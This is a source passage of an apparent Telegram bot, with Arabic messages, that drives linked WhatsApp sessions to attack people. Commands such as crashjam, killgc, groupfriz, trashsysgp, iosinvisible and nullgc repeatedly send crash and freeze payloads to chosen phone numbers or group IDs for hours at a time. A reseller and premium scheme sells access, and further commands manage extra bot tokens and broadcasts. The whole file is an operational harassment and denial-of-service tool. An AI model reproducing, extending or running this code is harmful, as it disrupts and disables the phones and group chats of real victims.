                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                await XLogic.Xdelay(client, targetJid);
                await CrashLogic.crashfinity(client, targetJid);
            } catch (err) {
                log('error', 'nullfinity', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe(['crashjam', 'trashsystem'], async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const s7CM = args[0].slice(1);

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /${s7CM} +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل ${s7CM} على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayMs = 2000;

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    
                    for (let i = 0; i < count; i++) {
                        await crashjamLogic.crashjam(client, targetJid);
                        await new Promise(res => setTimeout(res, delayMs));
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await crashjamLogic.crashjam(client, targetJid);
                        await new Promise(res => setTimeout(res, delayMs));
                    }
                }
            } catch (err) {
                log('error', s7CM, err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        // ==================== أوامر بجات الجروبات ====================

        SYLoVe(['killgc', 'groupfriz'], async (msg) => {
            try {
                const chatId = msg.chat.id.toString();
                const userId = msg.from.id.toString();
                const args = msg.text.split(' ');
                const s7CM = args[0].slice(1);
                const targetNum = args[1];
                const durationArg = args[2];

                if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

                const session = GetSessionForUser(userId, chatId);
                if (session.error) return S7.sendMessage(chatId, session.error);
                const client = session.sock;

                if (!targetNum || !targetNum.endsWith('@g.us')) {
                    return S7.sendMessage(chatId, `❌ اكتب آيدي جروب صح بينتهي بـ @g.us\nمثال: /${s7CM} 123456@g.us 1`);
                }
                
                if (!durationArg) {
                    return S7.sendMessage(chatId, `❌ حدد المدة بالساعات.\nمثال: /${s7CM} 123456@g.us 1`);
                }
                
                const hours = parseInt(durationArg);
                if (isNaN(hours) || hours <= 0) return S7.sendMessage(chatId, '❌ مدة غير صحيحة.');

                const targetJid = targetNum.trim();

                log('command', msg.from.first_name, `تشغيل ${s7CM} على الجروب ${targetJid} لمدة ${hours} ساعة`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(targetJid), parse_mode: 'HTML' });

                const delayMs = 2000;
                const endTime = Date.now() + hours * 60 * 60 * 1000;

                while (Date.now() < endTime) {
                    await gcFrzLogic.gcFrz(client, targetJid);
                    await new Promise(res => setTimeout(res, delayMs));
                }

            } catch (err) {
                log('error', s7CM, err.message);
                await S7.sendMessage(msg.chat.id, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('trashsysgp', async (msg) => {
            try {
                const chatId = msg.chat.id.toString();
                const userId = msg.from.id.toString();
                const args = msg.text.split(' ');
                const s7CM = args[0].slice(1);
                const targetNum = args[1];
                const durationArg = args[2];

                if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

                const session = GetSessionForUser(userId, chatId);
                if (session.error) return S7.sendMessage(chatId, session.error);
                const client = session.sock;

                if (!targetNum || !targetNum.endsWith('@g.us')) {
                    return S7.sendMessage(chatId, `❌ اكتب آيدي جروب صح بينتهي بـ @g.us\nمثال: /${s7CM} 123456@g.us 1`);
                }
                
                if (!durationArg) {
                    return S7.sendMessage(chatId, `❌ حدد المدة بالساعات.\nمثال: /${s7CM} 123456@g.us 1`);
                }
                
                const hours = parseInt(durationArg);
                if (isNaN(hours) || hours <= 0) return S7.sendMessage(chatId, '❌ مدة غير صحيحة.');

                const targetJid = targetNum.trim();

                log('command', msg.from.first_name, `تشغيل ${s7CM} على الجروب ${targetJid} لمدة ${hours} ساعة`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(targetJid), parse_mode: 'HTML' });

                const delayMs = 2000;
                const endTime = Date.now() + hours * 60 * 60 * 1000;

                while (Date.now() < endTime) {
                    await killsystemLogic.killsystem(client, targetJid);
                    await gcFrzLogic.gcFrz(client, targetJid);
                    await new Promise(res => setTimeout(res, delayMs));
                }

            } catch (err) {
                log('error', s7CM, err.message);
                await S7.sendMessage(msg.chat.id, `❌ حصل خطأ: ${err.message}`);
            }
        });

        // ==================== أوامر بجات iOS ====================

        SYLoVe(['iosinvisible', 'iosvisible'], async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const cmd = args[0].slice(1);

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /${cmd} +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل ${cmd} على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await IosLogic.IosInvisible(client, targetJid);
                        await delayFn(500);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await IosLogic.IosInvisible(client, targetJid);
                        await delayFn(500);
                    }
                }
            } catch (err) {
                log('error', cmd, err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('hidenseek', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (args.length < 3) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /hidenseek +2010xxxxxxx 1`);
            }

            const cleanTarget = args[1].replace(/[^0-9]/g, '');
            const targetJid = `${cleanTarget}@s.whatsapp.net`;

            try {
                const [exists] = await client.onWhatsApp(targetJid);
                if (!exists) return S7.sendMessage(chatId, `❌ الرقم ده مش مسجل في واتساب أصلاً.`);

                log('command', msg.from.first_name, `تشغيل hidenseek على الرقم: ${cleanTarget}`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(cleanTarget), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));

                if (args[2] === 'only') {
                    const count = parseInt(args[3]);
                    if (!count || count <= 0) return S7.sendMessage(chatId, '❌ اكتب عدد مرات صالح.');
                    for (let i = 0; i < count; i++) {
                        await IosLogic.IosInvisible(client, targetJid);
                        await delayFn(500);
                    }
                } else {
                    const hours = parseInt(args[2]);
                    if (!hours || hours <= 0) return S7.sendMessage(chatId, '❌ اكتب مدة ساعات صالحة.');
                    const endTime = Date.now() + hours * 60 * 60 * 1000;
                    while (Date.now() < endTime) {
                        await IosLogic.IosInvisible(client, targetJid);
                        await delayFn(500);
                    }
                }
            } catch (err) {
                log('error', 'hidenseek', err.message);
                S7.sendMessage(chatId, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe(['nullgc', 'xgroup', 'groupfinity', 'autoclosegc', 'groupui', 'groupmix', 'forcegroup'], async (msg) => {
            try {
                const chatId = msg.chat.id.toString();
                const userId = msg.from.id.toString();
                const args = msg.text.split(' ');
                const cmd = args[0].slice(1);
                const targetJid = args[1];
                const durationArg = args[2];

                if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

                const session = GetSessionForUser(userId, chatId);
                if (session.error) return S7.sendMessage(chatId, session.error);
                const client = session.sock;

                if (!targetJid || !targetJid.endsWith('@g.us')) {
                    return S7.sendMessage(chatId, `❌ اكتب آيدي جروب صح بينتهي بـ @g.us\nمثال: /${cmd} 123456@g.us 1`);
                }
                if (!durationArg) {
                    return S7.sendMessage(chatId, `❌ حدد المدة بالساعات.\nمثال: /${cmd} 123456@g.us 1`);
                }
                const hours = parseInt(durationArg);
                if (isNaN(hours) || hours <= 0) return S7.sendMessage(chatId, '❌ مدة غير صحيحة.');

                log('command', msg.from.first_name, `تشغيل ${cmd} على الجروب ${targetJid} لمدة ${hours} ساعة`);
                await S7.sendPhoto(chatId, LoveLogo, { caption: BvgSYLoVe(targetJid), parse_mode: 'HTML' });

                const delayFn = ms => new Promise(res => setTimeout(res, ms));
                const endTime = Date.now() + hours * 60 * 60 * 1000;

                while (Date.now() < endTime) {
                    await XgcLogic.Xgc(client, targetJid);
                    await delayFn(2000);
                }
            } catch (err) {
                log('error', 'groupcmds', err.message);
                S7.sendMessage(msg.chat.id, `❌ حصل خطأ: ${err.message}`);
            }
        });

        SYLoVe('listgc', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();

            if (!LoveGlobalState(userId)) {
                return sendSYLove(S7, chatId);
            }

            if (!waSessions || Object.keys(waSessions).length === 0) {
                return S7.sendMessage(chatId, '❌ مفيش أرقام متصلة، استخدم /reqpair للربط أولاً.');
            }

            let text = `⬣ <b>قائمة جروبات الواتساب المتصلة</b>\n\n`;
            let totalGroups = 0;
            let index = 1;

            for (const chatKey of Object.keys(waSessions)) {
                for (const session of waSessions[chatKey]) {
                    const sock = session.sock;
                    const num = session.num;

                    try {
                        const groupsObj = await sock.groupFetchAllParticipating();
                        const groups = Object.values(groupsObj);

                        if (groups.length === 0) continue;

                        text += `📱 <b>الرقم المتصل:</b> <code>${num}</code>\n`;
                        text += `━━━━━━━━━━━━━━━\n`;

                        for (const group of groups) {
                            const meta = await sock.groupMetadata(group.id);

                            text += `❏ جروب ${index++}\n`;
                            text += `│⭔ <b>الاسم:</b> ${meta.subject}\n`;
                            text += `│⭔ <b>الآيدي:</b> <code>${meta.id}</code>\n`;
                            text += `│⭔ <b>الأعضاء:</b> ${meta.participants.length}\n`;
                            text += `╰──────────────\n\n`;

                            totalGroups++;
                        }
                    } catch (err) {
                        log('error', 'LISTGC', `فشل جلب جروبات الرقم ${num}: ${err.message}`);
                    }
                }
            }

            if (totalGroups === 0) {
                return S7.sendMessage(chatId, '❌ مفيش أي جروبات موجودة في الأرقام المتصلة.');
            }

            text =
                `⬣ <b>بيانات الجروبات</b>\n\n` +
                `📦 <b>إجمالي الجروبات:</b> ${totalGroups}\n\n` +
                text;

            if (text.length > 4000) {
                const filePath = './Love/listgc.txt';
                fs.writeFileSync(filePath, text.replace(/<[^>]*>/g, ''));
                return S7.sendDocument(chatId, filePath);
            }

            S7.sendMessage(chatId, text, { parse_mode: 'HTML' });
        });

        SYLoVe('groupid', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const link = args[1];

            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);

            const session = GetSessionForUser(userId, chatId);
            if (session.error) return S7.sendMessage(chatId, session.error);
            const client = session.sock;

            if (!link || !link.includes('chat.whatsapp.com/')) {
                return S7.sendMessage(chatId, `❌ طريقة الاستخدام: /groupid [لينك الجروب]\nمثال: /groupid https://chat.whatsapp.com/Kzj...`);
            }

            try {
                const code = link.split('chat.whatsapp.com/')[1].trim();
                await S7.sendMessage(chatId, '🔍 <b>جاري فحص اللينك واستخراج البيانات...</b>', { parse_mode: 'HTML' });
                const groupInfo = await client.groupGetInviteInfo(code);
                const text = 
                    `🆔 <b>تم العثور على بيانات الجروب</b>\n` +
                    `────────────────────\n` +
                    `📌 <b>اسم الجروب:</b> ${groupInfo.subject}\n` +
                    `🔑 <b>آيدي الجروب:</b> <code>${groupInfo.id}</code>\n` +
                    `👑 <b>المالك:</b> <code>${groupInfo.owner || 'غير معروف'}</code>\n` +
                    `👥 <b>عدد الأعضاء:</b> ${groupInfo.size || 'غير معروف'}\n` +
                    `────────────────────\n` +
                    `<i>اضغط على الآيدي لنسخه</i>`;
                await S7.sendMessage(chatId, text, { parse_mode: 'HTML' });
            } catch (err) {
                log('error', 'groupid', err.message);
                S7.sendMessage(chatId, `❌ <b>لينك غير صالح أو تم إلغاؤه</b>\nالسبب: ${err.message}`, { parse_mode: 'HTML' });
            }
        });

        // ==================== أوامر الإدارة العامة ====================

        SYLoVe('addtoken', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const newToken = args[1];
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!newToken) return S7.sendMessage(chatId, 'الاستخدام: /addtoken <التوكن>');
            let db = getDB();
            if (db.tokens.find(t => t.token === newToken)) return S7.sendMessage(chatId, '❌ التوكن ده مضاف وشغال قبل كده.');
            const myBotsCount = db.tokens.filter(t => t.owner === userId).length;
            if (myBotsCount >= 5) return S7.sendMessage(chatId, '🚫 وصلت للحد الأقصى!\n\nمسموح لك تضيف <b>5 بوتات كحد أقصى</b>.', { parse_mode: 'HTML' });
            try {
                const tempBot = new SY(newToken, { polling: false });
                const botInfo = await tempBot.getMe();
                db.tokens.push({ token: newToken, owner: userId });
                saveDB(db);
                startSYloveBot(newToken);
                S7.sendMessage(chatId, `✅ تم تشغيل وربط التوكن بنجاح\nالبوت: ${botInfo.first_name}\nاليوزر: @${botInfo.username}`);
            } catch (e) {
                S7.sendMessage(chatId, '❌ التوكن مش شغال أو غير صالح.');
            }
        });

        SYLoVe('reqpair', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const number = args[1];
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!number) return S7.sendMessage(chatId, '❌ اكتب رقم التليفون مع كود الدولة.\nمثال: /reqpair +2010xxxxxxx');
            const cleanNumber = number.replace(/[^0-9]/g, '');
            await StartLovingSY(chatId, cleanNumber, S7);
        });

        SYLoVe('delpair', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const number = args[1];
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!number) return S7.sendMessage(chatId, '❌ اكتب رقم التليفون لحذف جلسته.\nمثال: /delpair +2010xxxxxxx');
            const cleanNumber = number.replace(/[^0-9]/g, '');
            const SYPaTH = `./Love/auth/${chatId}/${cleanNumber}`;
            if (fs.existsSync(SYPaTH)) {
                try {
                    fs.rmSync(SYPaTH, { recursive: true, force: true });
                    S7.sendMessage(chatId, `🗑️ تم مسح الجلسة بنجاح للرقم <b>${cleanNumber}</b>.`, { parse_mode: 'HTML' });
                } catch (err) {
                    S7.sendMessage(chatId, `❌ فشل مسح الجلسة: ${err.message}`);
                }
            } else {
                S7.sendMessage(chatId, `⚠️ مفيش أي جلسة متسجلة للرقم <b>${cleanNumber}</b>.`, { parse_mode: 'HTML' });
            }
        });

        SYLoVe('deltoken', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const delToken = args[1];
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!delToken) return S7.sendMessage(chatId, 'الاستخدام: /deltoken <التوكن>');
            let db = getDB();
            const tokenObj = db.tokens.find(t => t.token === delToken);
            if (!tokenObj || tokenObj.owner !== userId) return S7.sendMessage(chatId, '❌ مفيش توكن مسجل بالاسم ده يخصك.');
            db.tokens = db.tokens.filter(t => t.token !== delToken);
            saveDB(db);
            if (activeBots[delToken]) {
                await activeBots[delToken].stopPolling();
                delete activeBots[delToken];
            }
            log('info', `تم مسح التوكن: ${delToken.substring(0, 10)}...`);
            S7.sendMessage(chatId, '✅ تم مسح التوكن وإيقافه بنجاح.');
        });

        SYLoVe('mytoken', async (msg) => {
            const chatId = msg.chat.id;
            const userId = msg.from.id.toString();
            let db = getDB();
            const myTokens = db.tokens.filter(t => t.owner === userId);
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (myTokens.length === 0) return S7.sendMessage(chatId, '❌ أنت لسه مضفتش أي توكنات.');
            let text = '<b>البوتات المضافة الخاصة بيك</b>\n────────────────────\n\n';
            let count = 1;
            for (const item of myTokens) {
                try {
                    const bot = new SY(item.token, { polling: false });
                    const info = await bot.getMe();
                    text += `<b>${count}. ${info.first_name}</b>\n👤 اليوزر: <b>@${info.username}</b>\n🔑 التوكن:\n<code>${item.token}</code>\n────────────────────\n\n`;
                } catch {
                    text += `<b>${count}. ⚠️ بوت غير معروف/معطل</b>\n🔑 التوكن:\n<code>${item.token}</code>\n────────────────────\n\n`;
                }
                count++;
            }
            S7.sendMessage(chatId, text, { parse_mode: 'HTML' });
        });

        SYLoVe('addresell', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            const targetId = msg.text.split(' ')[1];
            if (!targetId) return S7.sendMessage(chatId, 'الاستخدام: /addresell ID');
            let db = getDB();
            if (db.resellers.includes(targetId)) return S7.sendMessage(chatId, 'اليوزر ده بالفعل مسجل كموزع.');
            db.resellers.push(targetId);
            saveDB(db);
            S7.sendMessage(chatId, `✅ تم إضافة الآيدي ${targetId} كموزع.`);
        });

        SYLoVe('delresell', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            const targetId = msg.text.split(' ')[1];
            if (!targetId) return S7.sendMessage(chatId, 'الاستخدام: /delresell ID');
            let db = getDB();
            if (!db.resellers.includes(targetId)) return S7.sendMessage(chatId, 'اليوزر مش موجود في قائمة الموزعين.');
            db.resellers = db.resellers.filter(id => id !== targetId);
            saveDB(db);
            S7.sendMessage(chatId, `✅ تم حذف الآيدي ${targetId} من قائمة الموزعين.`);
        });

        SYLoVe('listresell', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            let db = getDB();
            if (db.resellers.length === 0) return S7.sendMessage(chatId, 'مفيش أي موزعين مسجلين.');
            let text = 'قائمة الموزعين (Resellers):\n\n';
            for (let i = 0; i < db.resellers.length; i++) {
                const id = db.resellers[i].toString();
                try {
                    const user = await S7.getChat(id);
                    const username = user.username ? `@${user.username} : ` : '';
                    text += `${i + 1}. ${username}<code>${id}</code>\n`;
                } catch {
                    text += `${i + 1}. \`${id}\`\n`;
                }
            }
            text += '\n──────────────────';
            S7.sendMessage(chatId, text, { parse_mode: 'HTML' });
        });

        SYLoVe('broadcast', async (msg) => {
            const chatId = msg.chat.id.toString();
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            const userFile = path.join(LoveDir, 'user.json');
            if (!fs.existsSync(userFile)) return S7.sendMessage(chatId, '❌ مفيش قاعدة بيانات للمستخدمين. استنى لما حد يشغل البوت بـ /start.');
            const users = JSON.parse(fs.readFileSync(userFile));
            if (users.length === 0) return S7.sendMessage(chatId, '❌ مفيش مستخدمين متسجلين في القاعدة.');
            const args = msg.text.split(' ').slice(1).join(' ');
            const replyMsg = msg.reply_to_message;
            if (!args && !replyMsg) {
                return S7.sendMessage(chatId, '<b>طريقة الاستخدام:</b>\n1. <code>/broadcast نص الرسالة</code>\n2. أو اعمل Reply على صورة/فيديو واكتب <code>/broadcast</code>', { parse_mode: 'HTML' });
            }
            const statusMsg = await S7.sendMessage(chatId, `📣 <b>جاري بدء الإذاعة والنشر...</b>\n\n👥 عدد المستخدمين المستهدفين: ${users.length}`, { parse_mode: 'HTML' });
            let success = 0, failed = 0;
            for (const user of users) {
                try {
                    if (replyMsg) await S7.copyMessage(user.id, chatId, replyMsg.message_id);
                    else await S7.sendMessage(user.id, args, { parse_mode: 'HTML' });
                    success++;
                } catch { failed++; }
                await new Promise(resolve => setTimeout(resolve, 50));
            }
            await S7.editMessageText(`✅ <b>تم انتهاء الإذاعة</b>\n\n👥 إجمالي المستخدمين: <code>${users.length}</code>\n📨 وصل بنجاح: <code>${success}</code>\n🚫 فشل / حاظرين البوت: <code>${failed}</code>`, {
                chat_id: chatId,
                message_id: statusMsg.message_id,
                parse_mode: 'HTML'
            });
        });

        SYLoVe('addprem', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            let db = getDB();
            const isOwner = chatId === config.adminId;
            const isReseller = db.resellers.includes(chatId);
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!isOwner && !isReseller) return S7.sendMessage(chatId, unauthorized);
            const targetId = msg.text.split(' ')[1];
            if (!targetId) return S7.sendMessage(chatId, 'الاستخدام: /addprem ID');
            if (db.premium.includes(targetId)) return S7.sendMessage(chatId, 'اليوزر ده بالفعل عضو بريميوم.');
            db.premium.push(targetId);
            saveDB(db);
            S7.sendMessage(chatId, `⭐ تم إضافة الآيدي ${targetId} كعضو بريميوم.`);
        });

        SYLoVe('delprem', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            let db = getDB();
            const isOwner = chatId === config.adminId;
            const isReseller = db.resellers.includes(chatId);
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (!isOwner && !isReseller) return S7.sendMessage(chatId, unauthorized);
            const targetId = msg.text.split(' ')[1];
            if (!targetId) return S7.sendMessage(chatId, 'الاستخدام: /delprem ID');
            if (!db.premium.includes(targetId)) return S7.sendMessage(chatId, 'اليوزر ده مش بريميوم أصلاً.');
            db.premium = db.premium.filter(id => id !== targetId);
            saveDB(db);
            S7.sendMessage(chatId, `🗑️ تم حذف الآيدي ${targetId} من البريميوم.`);
        });

        SYLoVe('listprem', async (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            let db = getDB();
            if (db.premium.length === 0) return S7.sendMessage(chatId, 'مفيش أي مستخدمين بريميوم مسجلين.');
            let text = 'قائمة أعضاء البريميوم (Premium):\n\n';
            for (let i = 0; i < db.premium.length; i++) {
                const id = db.premium[i].toString();
                try {
                    const user = await S7.getChat(id);
                    const username = user.username ? `@${user.username} : ` : '';
                    text += `${i + 1}. ${username}<code>${id}</code>\n`;
                } catch {
                    text += `${i + 1}. \`${id}\`\n`;
                }
            }
            text += '\n──────────────────';
            S7.sendMessage(chatId, text, { parse_mode: 'HTML' });
        });

        SYLoVe('state', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            const args = msg.text.split(' ');
            const value = args[1];
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (chatId !== config.adminId) return S7.sendMessage(chatId, unauthorized);
            if (value !== '0' && value !== '1') return S7.sendMessage(chatId, 'الاستخدام: /state 0 أو /state 1');
            let db = getDB();
            db.state = Number(value);
            saveDB(db);
            S7.sendMessage(chatId, value === '0' ? '✅ تم ضبط الوضع على: الوضع المجاني (متاح للكل)' : '🔒 تم ضبط الوضع على: للأعضاء المميزين فقط (Premium Only)');
        });

        SYLoVe('listuser', (msg) => {
            const chatId = msg.chat.id.toString();
            const userId = msg.from.id.toString();
            if (!LoveGlobalState(userId)) return sendSYLove(S7, chatId);
            if (msg.chat.id.toString() !== config.adminId) return S7.sendMessage(msg.chat.id, unauthorized);
            const userFile = path.join(LoveDir, 'user.json');
            if (!fs.existsSync(userFile)) return S7.sendMessage(msg.chat.id, 'مفيش أي مستخدمين مسجلين.');
            const users = JSON.parse(fs.readFileSync(userFile));
            let list = 'قائمة المستخدمين:\n\n';
            users.forEach((u, i) => { list += `${i + 1}. ${u.name} (${u.id})\n`; });
            if (list.length > 4000) {
                const listPath = path.join(LoveDir, 'list.txt');
                fs.writeFileSync(listPath, list);
                S7.sendDocument(msg.chat.id, listPath);
            } else {
                S7.sendMessage(msg.chat.id, list);
            }
        });

    } catch (err) {
        log('error', 'STARTUP', `تعذر تشغيل البوت بالتوكن: ${token.substring(0, 10)}...`);
    }
}

// تشغيل البوت الأساسي
startSYloveBot(config.mainToken);

// تشغيل البوتات الإضافية
const db = getDB();
if (db.tokens && db.tokens.length > 0) {
    db.tokens.forEach(obj => startSYloveBot(obj.token));
} else {
    log('info', null, 'مفيش بوتات إضافية موجودة في الداتابيز.');
}
